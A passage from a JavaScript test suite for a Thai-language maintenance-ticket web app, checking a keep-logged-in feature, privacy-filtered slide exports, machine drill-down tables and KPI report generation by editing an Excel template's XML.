  const defs = g.configDefaults_(), d = defs.find((r) => r[0] === "วันค้างล็อกอิน");
  assert.ok(d && d[1] === 14 && /0 = ปิด/.test(d[2]) && /รีเซ็ต PIN/.test(d[2]), "มีค่าตั้งต้น 14 วัน พร้อมคำอธิบายเรื่องปิดฟีเจอร์และการตัดเมื่อรีเซ็ต PIN");
  assert.deepStrictEqual(Array.from(g.cfgRange_("วันค้างล็อกอิน", true)), [0, 90]);
  assert.strictEqual(g.cfgKind_("วันค้างล็อกอิน", 14), "num");
  const idx = fs.readFileSync("gas/index.html", "utf8");
  assert.ok(/data-keep-days="<\?= keepDays \?>"/.test(idx) && /t\.keepDays = /.test(codeSrc), "ค่าส่งเข้าหน้าเว็บทาง template (รู้ก่อนล็อกอิน)");

  // หน้าเว็บ: กล่องติ๊ก · ลำดับกู้เซสชัน · ล้างตอนออก
  const app = fs.readFileSync("gas/app.html", "utf8");
  assert.ok(/id="rememberInput"[^>]*type="checkbox"|type="checkbox"[^>]*id="rememberInput"/.test(idx) && /id="keepInput"[^>]*type="checkbox"|type="checkbox"[^>]*id="keepInput"/.test(idx), "มีช่องติ๊กจำอีเมล และ ค้างล็อกอิน");
  assert.ok(/id="keepRow"[^>]*hidden|hidden[^>]*id="keepRow"/.test(idx), "แถวค้างล็อกอินซ่อนไว้จนกว่าเซิร์ฟเวอร์เปิดฟีเจอร์");
  assert.ok(app.indexOf("restoreKept();") > app.indexOf("restoreTv();") && app.indexOf("restoreKept();") < app.indexOf("loadMe();                                   // กู้ตัวตน"), "กู้เซสชันที่ค้างไว้ก่อน loadMe");
  assert.ok(/function dropToken\(\)[\s\S]{0,400}?localStorage\.removeItem\(KEEP_KEY\)/.test(app), "ออกจากระบบ/เซสชันหมดอายุต้องล้างที่ค้างไว้");
  assert.ok(/gs\("apiLogin", email, pin, keep === true\)/.test(app), "ส่ง keep จริง ๆ ไปเซิร์ฟเวอร์เท่านั้น");
}

// ค้างล็อกอินฝั่งหน้าเว็บ: กู้เมื่อยังไม่ล็อกอินในแท็บนี้และยังไม่หมดอายุ · หมดอายุ/ข้อมูลเพี้ยน/บัญชี TV = ทิ้ง
{
  const mkStore = (init) => { const m = Object.assign({}, init); return { getItem: (k) => (k in m ? m[k] : null), setItem: (k, v) => { m[k] = String(v); }, removeItem: (k) => { delete m[k]; }, m }; };
  const data = (over) => Object.assign({ token: "TOK", user: { name: "ช่าง", role: "TECH" }, expiresInHours: 336 }, over);
  const run = (local, session) => { sandbox.localStorage = local; sandbox.sessionStorage = session; restoreKept(); return { local, session }; };

  let L = mkStore(), S = mkStore();
  sandbox.localStorage = L; keepSave(data());
  const saved = JSON.parse(L.m[KEEP_KEY]);
  assert.ok(saved.t === "TOK" && saved.me.name === "ช่าง" && Math.abs(saved.x - Date.now() - 336 * 3600e3) < 5000, "เก็บ token + ตัวตน + เวลาหมดอายุ");
  let r = run(L, S);
  assert.strictEqual(r.session.m[TOKEN_KEY], "TOK", "เปิดแท็บใหม่ = กู้ token เข้า sessionStorage");
  assert.strictEqual(JSON.parse(r.session.m.mt_me).name, "ช่าง");

  S = mkStore({ [TOKEN_KEY]: "THIS-TAB" });
  r = run(L, S);
  assert.strictEqual(r.session.m[TOKEN_KEY], "THIS-TAB", "แท็บนี้ล็อกอินอยู่แล้ว ห้ามทับ");

  L = mkStore({ [KEEP_KEY]: JSON.stringify({ t: "OLD", me: { name: "x", role: "TECH" }, x: Date.now() - 1000 }) });
  r = run(L, mkStore());
  assert.ok(!r.session.m[TOKEN_KEY] && !(KEEP_KEY in r.local.m), "หมดอายุแล้ว: ไม่กู้ และล้างทิ้ง");

  L = mkStore({ [KEEP_KEY]: JSON.stringify({ t: "TVTOK", me: { name: "จอ", role: "TV" }, x: Date.now() + 1e9 }) });
  r = run(L, mkStore());
  assert.ok(!r.session.m[TOKEN_KEY] && !(KEEP_KEY in r.local.m), "บัญชี TV ไม่ใช้ช่องทางนี้ (มีของตัวเอง)");

  L = mkStore({ [KEEP_KEY]: "{พัง" });
  assert.doesNotThrow(() => run(L, mkStore()), "ข้อมูลเพี้ยนต้องไม่ทำหน้าเว็บพัง");
  assert.doesNotThrow(() => { sandbox.localStorage = { getItem() { throw new Error("blocked"); }, setItem() { throw new Error("blocked"); }, removeItem() { throw new Error("blocked"); } }; keepSave(data()); restoreKept(); }, "ที่เก็บถูกบล็อก (โหมดส่วนตัว) ต้องไม่ error");
}

// รูปรายการซ่อมสำหรับสไลด์: ข้อมูลล้วน (ไม่มีค่าใช้จ่าย/ผู้แจ้ง) · แบ่งหน้า 8 แถว · ตัดข้อความไม่ล้นช่อง
{
  const T = (id, o) => Object.assign({ ticket_id: id, machine_name: "XPE 2", description: "ท่านปรับระดับ ไม่สามารถหมุนได้", priority: "วิกฤต", assignee: "ช่างลีฬ, ช่างตั้ม", created_at: "2026-09-24T07:38:00Z", due_at: "2026-09-25T07:38:00Z", status: STATUS.WAIT, cost: 123400, reporter: "สมชาย ใจดี" }, o || {});
  const rows = slideRows([T("MT-1"), T("MT-2", { assignee: "", priority: "ปกติ", due_at: "", cost: 0 }), T("MT-3", { due_at: new Date(Date.now() + 3 * 864e5).toISOString() }), T("MT-4", { status: STATUS.DONE })]);
  assert.strictEqual(rows.length, 4);
  assert.deepStrictEqual(Object.keys(rows[0]).sort(), ["created", "due", "id", "late", "machine", "pri", "status", "symptom", "who"], "ฟิลด์ที่ออกสไลด์ตายตัว");
  const dump = JSON.stringify(rows);
  assert.ok(!dump.includes("123400") && !dump.includes("สมชาย") && !/cost|reporter/.test(dump), "ค่าใช้จ่ายและชื่อผู้แจ้งต้องไม่หลุดเข้ารูปสไลด์");
  assert.strictEqual(rows[0].who, "ช่างลีฬ, ช่างตั้ม"); assert.strictEqual(rows[1].who, "ยังไม่มอบหมาย");
  assert.strictEqual(rows[0].late, true, "เลยกำหนด = ตัวแดง"); assert.strictEqual(rows[2].late, false); assert.strictEqual(rows[1].due, "-"); assert.strictEqual(rows[3].late, false, "ปิดแล้วไม่ถือว่าเลย");
  assert.ok(rows[0].symptom === "ท่านปรับระดับ ไม่สามารถหมุนได้" && rows[0].id === "MT-1" && rows[0].status === STATUS.WAIT);
  assert.strictEqual(SLIDE_COLS.reduce((a, c) => a + c[1], 0), SLIDE_W - 2 * SLIDE_M, "คอลัมน์รวมกันพอดีความกว้างสไลด์หักขอบ");
  const many = Array.from({ length: 19 }, (_, i) => i);
  assert.deepStrictEqual(Array.from(slidePages(many).map((x) => x.length)), [8, 8, 3]);
  assert.deepStrictEqual(Array.from(slidePages([]).map((x) => x.length)), []);
  assert.deepStrictEqual(Array.from(slidePages(many.slice(0, 8)).map((x) => x.length)), [8]);

  const ctx = { measureText: (t) => ({ width: String(t).length * 10 }) };
  assert.deepStrictEqual(Array.from(slideWrap(ctx, "สั้น", 200, 2)), ["สั้น"]);
  const w = Array.from(slideWrap(ctx, "abcdefghij ".repeat(8), 200, 2));
  assert.strictEqual(w.length, 2); assert.ok(w[1].endsWith("…") && w.every((l) => ctx.measureText(l).width <= 200), "เกิน 2 บรรทัดตัดด้วย … และไม่ล้นความกว้าง");
  assert.deepStrictEqual(Array.from(slideWrap(ctx, "", 200, 2)), [""], "ว่าง = บรรทัดว่างหนึ่งบรรทัด");
  assert.ok(Array.from(slideWrap(ctx, "ก".repeat(60), 100, 3)).every((l) => ctx.measureText(l).width <= 100), "ข้อความยาวไม่มีช่องว่างก็ต้องตัดตามความกว้าง");

  const idx2 = fs.readFileSync("gas/index.html", "utf8"), app2 = fs.readFileSync("gas/app.html", "utf8");
  assert.ok(/id="bulkImg"/.test(idx2) && /getElementById\("bulkImg"\)|\$\("#bulkImg"\)\?\.addEventListener\("click", exportSlides\)/.test(app2), "ปุ่มบันทึกเป็นรูปอยู่ในแถบเลือก และผูกกับ exportSlides");
  assert.ok(!/#bulkImg[^;]*cost/.test(app2), "ไม่ใส่ค่าใช้จ่ายในสไลด์");

  // การ์ดตัวเลขสรุปเป็นรูป JPG: จัดคอลัมน์ · ทุกแถบที่ขึ้นปุ่มต้องมีอยู่จริงในหน้า
  assert.deepStrictEqual(Array.from([1, 2, 3, 4, 5, 6, 7, 8, 10].map(statsCols)), [1, 2, 3, 4, 5, 3, 4, 4, 5], "ไม่เกิน 5 ใบแถวเดียว มากกว่านั้นแบ่งสองแถว");
  Object.keys(STAT_SAVE).forEach((id) => assert.ok(new RegExp('id="' + id + '"[^>]*class="[^"]*grid').test(idx2), "แถบการ์ด " + id + " ไม่มีใน index.html"));
  assert.ok(STAT_SAVE.ovStats && /initBulk\(\);\s*attachStatSaves\(\)/.test(app2), "ตั้งปุ่มของแถบการ์ดตอนเริ่มหน้า (นอกกล่องการ์ด เพราะการ์ดถูกวาดทับ)");
  assert.ok(/box\.before\(row\)/.test(app2) && /\.stat-save-row/.test(fs.readFileSync("gas/styles.html", "utf8")));
}

// กดแถวเครื่องในตาราง Pivot/Ranking → ดูใบของเครื่องนั้นในช่วงเวลาเดียวกัน (ใช้โมดอลรายละเอียดเดียวกับการ์ด KPI)
{
  const rows = [
    mk("A1", "XPE 2", "2026-03-02T08:00:00Z", { status: STATUS.DONE, completed_at: "2026-03-03T08:00:00Z", cost: 1000, description: "เสียงดัง" }),
    mk("A2", "XPE 2", "2026-03-10T08:00:00Z", { status: STATUS.WAIT, cost: 250, description: "ท่านปรับระดับ" }),
    mk("A3", "Cut Slot2", "2026-03-05T08:00:00Z", { status: STATUS.DONE, completed_at: "2026-03-06T08:00:00Z", cost: 5000 }),
    mk("A4", "XPE 2", "2026-03-06T08:00:00Z", { status: STATUS.DONE, completed_at: "2026-03-07T08:00:00Z", cost: 0 }),
  ];
  const p = { list: rows };
  const all = kpiDrill("machine", {}, p, 72, "XPE 2");
  assert.deepStrictEqual(Array.from(all.rows.map((r) => r.cells[0])), ["A2", "A4", "A1"], "เฉพาะเครื่องที่กด เรียงใหม่ไปเก่า");
  assert.ok(all.rows.every((r) => r.id), "ทุกแถวกดเปิดใบต่อได้");
  assert.deepStrictEqual(Array.from(all.head), ["เลขที่", "อาการ", "ความสำคัญ", "วันที่แจ้ง", "ผู้รับผิดชอบ", "ค่าใช้จ่าย", "สถานะ"]);
  all.rows.forEach((r) => assert.strictEqual(r.cells.length, all.head.length, "จำนวนช่องตรงกับหัวตาราง"));
  assert.ok(/XPE 2/.test(all.title) && /3 ใบ/.test(all.formula) && /1,250/.test(all.formula), "หัวและสรุปบอกชื่อเครื่อง จำนวนใบ ยอดรวม: " + all.formula);
  assert.ok(all.sums && /1,250/.test(all.sums[5]) && all.sums.filter(Boolean).length === 1, "ยอดรวมอยู่ที่หัวคอลัมน์ค่าใช้จ่าย");
  const done = kpiDrill("machine:ซ่อมแล้ว", {}, p, 72, "XPE 2");
  assert.deepStrictEqual(Array.from(done.rows.map((r) => r.cells[0])), ["A4", "A1"], "ตัวกรองสถานะของ Pivot ต้องตามมาด้วย ไม่งั้นจำนวนในตารางกับในรายละเอียดไม่ตรงกัน");
  assert.ok(/ซ่อมแล้ว/.test(done.formula));
  assert.strictEqual(kpiDrill("machine:รอซ่อม", {}, p, 72, "XPE 2").rows.length, 1);
  assert.strictEqual(kpiDrill("machine", {}, p, 72, "ไม่มีเครื่องนี้").rows.length, 0);
  assert.strictEqual(kpiDrill("machine", {}, p, 72, "").rows.length, 0, "ไม่ส่งชื่อเครื่อง = ไม่มีแถว (ไม่ใช่ทุกใบ)");

  const app3 = fs.readFileSync("gas/app.html", "utf8");
  ["pvCostBody", "pvCountBody", "rankBody"].forEach((id) => { const at = app3.indexOf('#' + id + '").innerHTML'); assert.ok(at > 0 && app3.slice(at, at + 900).includes("data-mdrill"), id + " ต้องมีแถวที่กดได้ (data-mdrill)"); });
  assert.ok(/closest\("\[data-mdrill\]"\)/.test(app3) && /openKpiDrill\("machine/.test(app3), "ผูกการกดแถวกับโมดอลรายละเอียด");
  assert.ok(/e\.key === "Enter"/.test(app3.slice(app3.indexOf('closest("[data-mdrill]")') - 600, app3.indexOf('closest("[data-mdrill]")') + 600)), "กดด้วยคีย์บอร์ด (Enter) ได้");
  assert.ok(/tr\[data-mdrill\]/.test(fs.readFileSync("gas/styles.html", "utf8")), "แถวที่กดได้ต้องดูออกว่ากดได้");
}

// Export KPI Report (ฟอร์ม DCC): เขียนเซลล์ลง XML ของฟอร์มจริง · เดือนไม่มีข้อมูลว่าง · Judgement ตามเป้าที่ประกาศ · แพ็กเกจไม่พัง
if (fs.existsSync("gas/KpiTemplate.gs")) {
  const zlib = require("zlib");
  const tplGs = fs.readFileSync("gas/KpiTemplate.gs", "utf8");
  const tctx = {}; vm.runInNewContext(tplGs, tctx);
  const buf = Buffer.from(tctx.KPI_TPL_B64, "base64");
  const readZip = (b) => {                                           /* อ่าน zip แบบเล็กสุดด้วย zlib ในตัว — ไม่ต้องพึ่งไลบรารี */
    let e = b.length - 22; while (e > 0 && b.readUInt32LE(e) !== 0x06054b50) e--;
    const n = b.readUInt16LE(e + 10); let p = b.readUInt32LE(e + 16); const files = {};
    for (let i = 0; i < n; i++) {
      const method = b.readUInt16LE(p + 10), csize = b.readUInt32LE(p + 20), nl = b.readUInt16LE(p + 28), xl = b.readUInt16LE(p + 30), cl = b.readUInt16LE(p + 32), off = b.readUInt32LE(p + 42);
      const name = b.slice(p + 46, p + 46 + nl).toString("utf8"), ln = b.readUInt16LE(off + 26), lx = b.readUInt16LE(off + 28);
      const data = b.slice(off + 30 + ln + lx, off + 30 + ln + lx + csize);
      files[name] = method === 8 ? zlib.inflateRawSync(data) : data; p += 46 + nl + xl + cl;
    }
    return files;
  };
  const Z = readZip(buf), txt = (n) => Z[n].toString("utf8");
  const K = sandbox.kpiFns;

  // โครงของแม่แบบ: 4 ชีต · 4 กราฟ · โลโก้ · ลำดับชีตตรงกับที่โค้ดอ้าง
  const wbXml = txt("xl/workbook.xml");
  assert.deepStrictEqual([...wbXml.matchAll(/<sheet name="([^"]+)"/g)].map((m) => m[1]), ["เปอร์เซ็นBreakdown", "เปอร์เซ็นใบแจ้งซ่อมคงค้าง", "เปอร์เซ็นการทำ PM", "เปอร์เซ็นการซ่อมซ้ำ"], "ลำดับ 4 ชีตของฟอร์ม");
  ["xl/charts/chart1.xml", "xl/charts/chart2.xml", "xl/charts/chart3.xml", "xl/charts/chart4.xml", "xl/media/image1.png"].forEach((p) => assert.ok(Z[p], "แม่แบบขาด " + p));
  assert.ok(/FM-MR-06/.test(txt("xl/sharedStrings.xml")), "ฟอร์มต้องเป็น FM-MR-06");
  Object.values(K.KPI_SHEETS).forEach((p) => assert.ok(Z[p], p));

  // xlCell
  const X = '<row><c r="B16" s="84"><v>0</v></c><c r="B1" s="9"/><c r="C16" s="85" t="s"><v>3</v></c><c r="D16" s="7"><f>(D16/D17)</f><v>5</v></c></row>';
  assert.strictEqual(K.xlCell(X, "B16", { n: 12 }), X.replace('<c r="B16" s="84"><v>0</v></c>', '<c r="B16" s="84"><v>12</v></c>'), "แก้ค่า คง style เดิม และไม่ไปจับ B1");
  assert.ok(K.xlCell(X, "B1", { n: 1 }).includes('<c r="B1" s="9"><v>1</v></c>') && K.xlCell(X, "B1", { n: 1 }).includes('<c r="B16" s="84"><v>0</v></c>'));
  assert.ok(K.xlCell(X, "C16", null).includes('<c r="C16" s="85"/>'), "เซลล์ข้อความเดิมถูกล้างได้");
  assert.ok(K.xlCell(X, "D16", { f: 'IF(D18<=0.03, "A", "B")', v: "A" }).includes('<c r="D16" s="7" t="str"><f>IF(D18&lt;=0.03, "A", "B")</f><v>A</v></c>'), "สูตรข้อความ escape < และมีค่าแคช");
  assert.ok(K.xlCell(X, "D16", { f: "(D16/D17)", v: 0.0213 }).includes('<c r="D16" s="7"><f>(D16/D17)</f><v>0.0213</v></c>'));
  assert.ok(K.xlCell(X, "B16", { s: "a<b & ก" }).includes('<is><t xml:space="preserve">a&lt;b &amp; ก</t></is>'), "ข้อความถูก escape");
  assert.throws(() => K.xlCell(X, "Z99", { n: 1 }), /ไม่พบเซลล์ Z99/);
  assert.strictEqual(K.xlCell(X, "Z99", { n: 1 }, true), X, "optional ข้ามได้");

  // kpiOpenAt: ค้าง ณ เวลานั้น
  const end = Date.parse("2026-08-31T17:00:00Z");
  const T1 = (o) => Object.assign({ created_at: "2026-08-10T01:00:00Z", status: STATUS.WAIT }, o);
  assert.strictEqual(K.kpiOpenAt(T1(), end), true);
  assert.strictEqual(K.kpiOpenAt(T1({ created_at: "2026-09-02T01:00:00Z" }), end), false, "แจ้งหลังสิ้นเดือน = ยังไม่มีในเดือนนั้น");
  assert.strictEqual(K.kpiOpenAt(T1({ status: STATUS.DONE, completed_at: "2026-08-20T01:00:00Z" }), end), false, "ปิดก่อนสิ้นเดือน");
  assert.strictEqual(K.kpiOpenAt(T1({ status: STATUS.DONE, completed_at: "2026-09-05T01:00:00Z" }), end), true, "สิ้นเดือนยังค้าง (ปิดทีหลัง) ต้องนับในเดือนนั้น");
  assert.strictEqual(K.kpiOpenAt(T1({ status: STATUS.DONE }), end), false, "ปิดแล้วแต่ไม่มีเวลาปิด (ข้อมูลเก่า) ไม่ปั้นเป็นงานค้าง");

  // kpiReportEdits
  const R = (o) => Object.assign({ total: 30, bdMin: 0, runMin: 0, open: 0, repeat: 0, pmPlan: 0, pmDone: 0 }, o);
  const rows = Array(12).fill(null);
  rows[0] = R({ bdMin: 200, runMin: 10000, open: 0, repeat: 2, pmPlan: 10, pmDone: 10 });          // Breakdown 2% ผ่าน · ซ่อมซ้ำ 6.7% ผ่าน · PM 100% ผ่าน
  rows[1] = R({ total: 20, bdMin: 600, runMin: 10000, open: 3, repeat: 3, pmPlan: 10, pmDone: 9 }); // 6% ตก · ซ่อมซ้ำ 15% ตก · PM 90% ตก · คงค้าง 3 ตก
  rows[2] = R({ total: 0, open: 0, pmPlan: 0 });                                                   // ไม่มีชั่วโมงทำงาน/PM/ใบ
  const E = K.kpiReportEdits(rows), get = (key, ref) => (E[key].find((x) => x[0] === ref) || [])[1];
  assert.deepStrictEqual(JSON.parse(JSON.stringify([get("breakdown", "B16"), get("breakdown", "B17")])), [{ n: 200 }, { n: 10000 }]);
  assert.strictEqual(get("breakdown", "B20").v, "Achieve"); assert.strictEqual(get("breakdown", "C20").v, "Non-Achieve");
  assert.ok(/B18<=0.03/.test(get("breakdown", "B20").f), "Breakdown ตัดที่ ≤3% ตามบรรทัดเป้าหมายในฟอร์ม ไม่ใช่ ≤100");
  assert.strictEqual(get("breakdown", "D18"), null, "เดือนที่ไม่มีชั่วโมงทำงาน = ว่าง ไม่ใช่ 0/#DIV/0!");
  assert.strictEqual(get("breakdown", "E16"), null); assert.strictEqual(get("breakdown", "M20"), null, "เดือนอนาคตว่าง");
  assert.strictEqual(get("breakdown", "B21").s, "ไม่บรรลุเป้าหมาย", "สรุป = ผลของเดือนล่าสุดที่มีข้อมูล (ก.พ.)");
  assert.strictEqual(get("open", "C27").n, 3); assert.strictEqual(get("open", "C30").v, "Non-Achieve"); assert.strictEqual(get("open", "B30").v, "Achieve");
  assert.strictEqual(get("open", "D26").n, 0, "เดือนที่มีแถวแต่ไม่มีใบ = 0 ใบ (ต่างจากไม่มีข้อมูล)");
  assert.strictEqual(get("open", "E26"), null);
  assert.strictEqual(get("open", "B32").s, "บรรลุเป้าหมาย", "ชีตใบคงค้าง: เดือนล่าสุดที่มีแถว (มี.ค.) ไม่มีงานค้าง"); assert.strictEqual(get("open", "B33").s, "ไม่มี ใบแจ้งซ่อมคงค้าง");
  assert.strictEqual(get("pm", "B20").v, "Achieve"); assert.strictEqual(get("pm", "C20").v, "Non-Achieve"); assert.strictEqual(get("pm", "C18").v, 90); assert.strictEqual(get("pm", "D17"), null);
  assert.strictEqual(get("repeat", "B20").v, "Achieve"); assert.strictEqual(get("repeat", "C20").v, "Non-Achieve"); assert.ok(Math.abs(get("repeat", "B18").v - 6.6667) < 0.001);
  assert.strictEqual(get("repeat", "C16").v, 20, "แถว 16 ชีตซ่อมซ้ำอ้างแถว 26 ของชีตใบคงค้างตามฟอร์มเดิม"); assert.ok(/^เปอร์เซ็นใบแจ้งซ่อมคงค้าง!C26$/.test(get("repeat", "C16").f));
  ["breakdown", "pm", "repeat"].forEach((key) => ["B23", "B33", "B45"].forEach((ref) => assert.deepStrictEqual(JSON.parse(JSON.stringify(get(key, ref))), { s: "" }, key + " " + ref + " ต้องล้างให้ผู้รับผิดชอบกรอกเอง")));
  const none = K.kpiReportEdits(Array(12).fill(null));
  assert.strictEqual((none.breakdown.find((x) => x[0] === "B21") || [])[1].s, "", "ไม่มีข้อมูลเลย = ไม่เขียนผลสรุป");

  // แพ็กเกจจริง: ใส่ข้อมูลแล้วต้องไม่มีสูตรแชร์กำพร้า ไม่มีค่า error ค้างในช่องที่แก้ และตัดของที่ทำให้ Excel ขอซ่อมไฟล์
  const need = [...Object.values(K.KPI_SHEETS), "[Content_Types].xml", "xl/_rels/workbook.xml.rels", "xl/workbook.xml", "xl/styles.xml", ...Object.keys(Z).filter((p) => /^xl\/charts\/chart\d+\.xml$/.test(p))];
  const parts = {}; need.forEach((p) => { parts[p] = txt(p); });
  const out = K.kpiPatchPackage(parts, rows, 2026);
  [1, 2, 3, 4].forEach((n) => {
    const titles = [...out.parts["xl/charts/chart" + n + ".xml"].matchAll(/<a:t>([^<]*)<\/a:t>/g)].map((m) => m[1]).join("");
    assert.ok(/ประจำปี\s*2569/.test(titles) && !/ประจำปี\s*2568/.test(titles), "หัวกราฟชีต " + n + " ต้องเป็นปี พ.ศ. ของรายงาน (2569) — ฟอร์มต้นฉบับค้างเป็น 2568: " + titles);
  });
  const stx = out.parts["xl/styles.xml"], nx = Number(/<cellXfs count="(\d+)">/.exec(stx)[1]);
  assert.strictEqual(nx, Number(/<cellXfs count="(\d+)">/.exec(parts["xl/styles.xml"])[1]) + 1, "เพิ่มสไตล์ % ทศนิยมหนึ่งแบบ");
  assert.ok(stx.includes('numFmtId="10" applyNumberFormat="1"') && (stx.match(/<xf /g) || []).length === (parts["xl/styles.xml"].match(/<xf /g) || []).length + 1);
  assert.ok(new RegExp('<c r="B18" s="' + (nx - 1) + '"').test(out.parts[K.KPI_SHEETS.breakdown]), "แถว % Breakdown ใช้รูปแบบ 0.00% ไม่ใช่ปัดเป็นจำนวนเต็ม (3.4% ต้องไม่ขึ้น 3%)");
  assert.deepStrictEqual(Array.from(out.remove), ["xl/calcChain.xml"]);
  assert.ok(!/calcChain/.test(out.parts["[Content_Types].xml"]) && !/calcChain/.test(out.parts["xl/_rels/workbook.xml.rels"]), "ตัดการอ้าง calcChain");
  assert.ok(/<calcPr [^>]*fullCalcOnLoad="1"/.test(out.parts["xl/workbook.xml"]) && !/absPath|F:\\\\BRT/.test(out.parts["xl/workbook.xml"]), "คำนวณใหม่ตอนเปิด + ไม่ทิ้งพาธไดรฟ์ของผู้สร้าง");
  Object.values(K.KPI_SHEETS).forEach((p) => {
    const x = out.parts[p];
    const masters = new Set([...x.matchAll(/<f t="shared" ref="[^"]+" si="(\d+)"/g)].map((m) => m[1]));
    [...x.matchAll(/<f t="shared" si="(\d+)"\/>/g)].forEach((m) => assert.ok(masters.has(m[1]), p + ": สูตรแชร์ si=" + m[1] + " ไม่มีตัวแม่ — Excel จะขอซ่อมไฟล์"));
    assert.ok(!/t="e"/.test(x.slice(x.indexOf('<row r="15"'), x.indexOf('<row r="22"'))) || p.endsWith("sheet2.xml"), p + ": มีค่า error (#DIV/0!) ค้างในตาราง");
    assert.ok(/<drawing /.test(x), p + ": ต้องยังมีกราฟ/โลโก้ (drawing)");
  });
  assert.ok(out.parts[K.KPI_SHEETS.breakdown].includes('<c r="B16" s="84"><v>200</v></c>') && /<c r="B20"[^>]*t="str"><f>IF\(B18&lt;=0.03, "Achieve", "Non-Achieve"\)<\/f><v>Achieve<\/v>/.test(out.parts[K.KPI_SHEETS.breakdown]));
  assert.ok(/<c r="D16" s="\d+"\/>/.test(out.parts[K.KPI_SHEETS.breakdown]), "เดือนที่ไม่มีข้อมูลคงรูปแบบเซลล์ (style) แต่ค่าว่าง");

  // ลำดับงานตอนส่งออกจริง (เคยพังเพราะเอาค่าคืนของ ensureJsZip มาใช้เป็นตัวไลบรารี ซึ่งคืนว่าง) — ใช้ JSZip ปลอมที่อ่าน/เขียนแม่แบบจริง
  PENDING.push((async () => {
  const store = {}; Object.keys(Z).forEach((n) => { store[n] = Z[n].toString("utf8"); });
  const fakeZip = { files: store, file(n, v) { if (v === undefined) return store[n] === undefined ? null : { async: async () => store[n] }; store[n] = v; return this; }, remove(n) { delete store[n]; }, async generateAsync(o) { return { opts: o, files: Object.keys(store) }; } };
  const built = await K.kpiBuildXlsx({ loadAsync: async (b64, o) => { assert.strictEqual(o.base64, true); assert.strictEqual(b64, tctx.KPI_TPL_B64); return fakeZip; } }, tctx.KPI_TPL_B64, rows, 2026);
  assert.ok(!built.files.includes("xl/calcChain.xml") && built.files.includes("xl/media/image1.png") && built.files.includes("xl/charts/chart1.xml"), "ลบ calcChain แต่โลโก้/กราฟยังอยู่");
  assert.ok(store["xl/worksheets/sheet1.xml"].includes('<c r="B16" s="84"><v>200</v></c>') && store["xl/charts/chart1.xml"].includes("2569") === true || /ประจำปี\s*2569|2569/.test(store["xl/charts/chart2.xml"]), "เขียนกลับลง zip แล้ว");
  assert.ok(built.opts.type === "blob" && /spreadsheetml\.sheet/.test(built.opts.mimeType), "ชนิดไฟล์ xlsx");
  assert.ok(/await Promise\.all\(\[ensureJsZip\(\), gsAuth\("apiKpiTemplate"\), gsAuth\("apiKpiNotes", year\)/.test(app4) && /kpiBuildXlsx\(window\.JSZip,/.test(app4), "ต้องใช้ window.JSZip หลังโหลดเสร็จ ไม่ใช่ค่าที่ ensureJsZip คืน");
  })());

  // ผูกกับหน้าเว็บ/เซิร์ฟเวอร์
  const idx4 = fs.readFileSync("gas/index.html", "utf8"), app4 = fs.readFileSync("gas/app.html", "utf8"), code4 = fs.readFileSync("gas/Code.gs", "utf8");
  assert.ok(/<option value="kpi">KPI Report แผนก/.test(idx4) && /v === "kpi"/.test(app4) && /=== "kpi"\) return exportKpiReport\(\)/.test(app4), "ตัวเลือก KPI Report ใน Export ผูกครบ");
  const sctx = {}; vm.runInNewContext(code4, sctx); vm.runInContext(tplGs, vm.createContext(sctx));
  const reqCalls = []; sctx.requireAuth_ = (t, role, ro) => { reqCalls.push([t, role, ro]); return { name: "x" }; };
  assert.ok(sctx.apiKpiTemplate("tok").b64.length > 100000);
  assert.ok(reqCalls.length === 1 && reqCalls[0][1] === "LEAD" && reqCalls[0][2] === undefined, "ต้อง LEAD ขึ้นไป และไม่ยอมให้ TV (ไม่ส่ง readOnlyOk)");

  // ═══ หมายเหตุของ KPI ที่ไม่บรรลุเป้า (สาเหตุ · การแก้ไข · การป้องกัน รายเดือน → 3 กล่องในไฟล์ KPI Report) ═══
  {
    const JJ = (o) => JSON.parse(JSON.stringify(o));
    const getE = (E, key, ref) => (E[key].find((x) => x[0] === ref) || [])[1];

    // 1) เกณฑ์ผ่าน/ตก: ตัวเดียวกับช่อง Judgement · เท่าเป้าพอดี = ผ่าน · ไม่มีข้อมูล = null (ไม่ใช่ตก)
    assert.deepStrictEqual(JJ(K.kpiVerdict(null)), { breakdown: null, open: null, pm: null, repeat: null });
    assert.deepStrictEqual(JJ(K.kpiVerdict(R({ bdMin: 300, runMin: 10000, open: 0, repeat: 3, total: 30, pmPlan: 10, pmDone: 10 }))), { breakdown: true, open: true, pm: true, repeat: true }, "เท่าเป้าพอดีผ่าน (≤3% · 0 ใบ · 100% · ≤10%)");
    assert.deepStrictEqual(JJ(K.kpiVerdict(R({ bdMin: 301, runMin: 10000, open: 1, repeat: 4, total: 30, pmPlan: 10, pmDone: 9 }))), { breakdown: false, open: false, pm: false, repeat: false }, "เกินเป้านิดเดียวก็ตก");
    assert.deepStrictEqual(JJ(K.kpiVerdict(R({ total: 0 }))), { breakdown: null, open: true, pm: null, repeat: null }, "ไม่มีข้อมูล = null");

    // 2) ตัดบรรทัด: ตัดที่ช่องว่างก่อน · ไม่ฉีกวรรณยุกต์/สระจากพยัญชนะ · ไม่ทิ้งสระหน้าไว้ท้ายบรรทัด
    assert.deepStrictEqual(Array.from(K.kpiWrap("ab cd ef", 5)), ["ab cd", "ef"]);
    assert.deepStrictEqual(Array.from(K.kpiWrap("กกกกกิก", 5)), ["กกกก", "กิก"], "ไม่ตัดหน้าสระอิ");
    assert.deepStrictEqual(Array.from(K.kpiWrap("กกกกเก", 5)), ["กกกก", "เก"], "ไม่ทิ้งสระเอไว้ท้ายบรรทัด");
    assert.deepStrictEqual(Array.from(K.kpiWrap("สั้น", 70)), ["สั้น"]);

    // 3) ข้อความของแต่ละหัวข้อ: เฉพาะเดือนที่ตก · เรียงตามเดือน · ตกแต่ยังเขียนไม่ครบสามหัวข้อ = missing
    const NT = { "02": { pm: { cause: "ช่างลาออก 2 คน งานค้างสะสม", fix: "จ้างช่างชั่วคราว", prevent: "" }, breakdown: { cause: "เกียร์ Extrusion 2 ขัดข้อง รออะไหล่นำเข้า 5 วัน", fix: "เปลี่ยนเกียร์ใหม่", prevent: "ตรวจน้ำมันเกียร์ทุกเดือน" } },
                 "01": { pm: { cause: "ม.ค. ผ่านเป้าแล้ว ต้องไม่ถูกใช้" } },
                 "03": { pm: { cause: "มี.ค. ไม่มีข้อมูล ต้องไม่ถูกใช้", fix: "x", prevent: "y" }, breakdown: { cause: "มี.ค. ไม่มีข้อมูล", fix: "x", prevent: "y" } } };
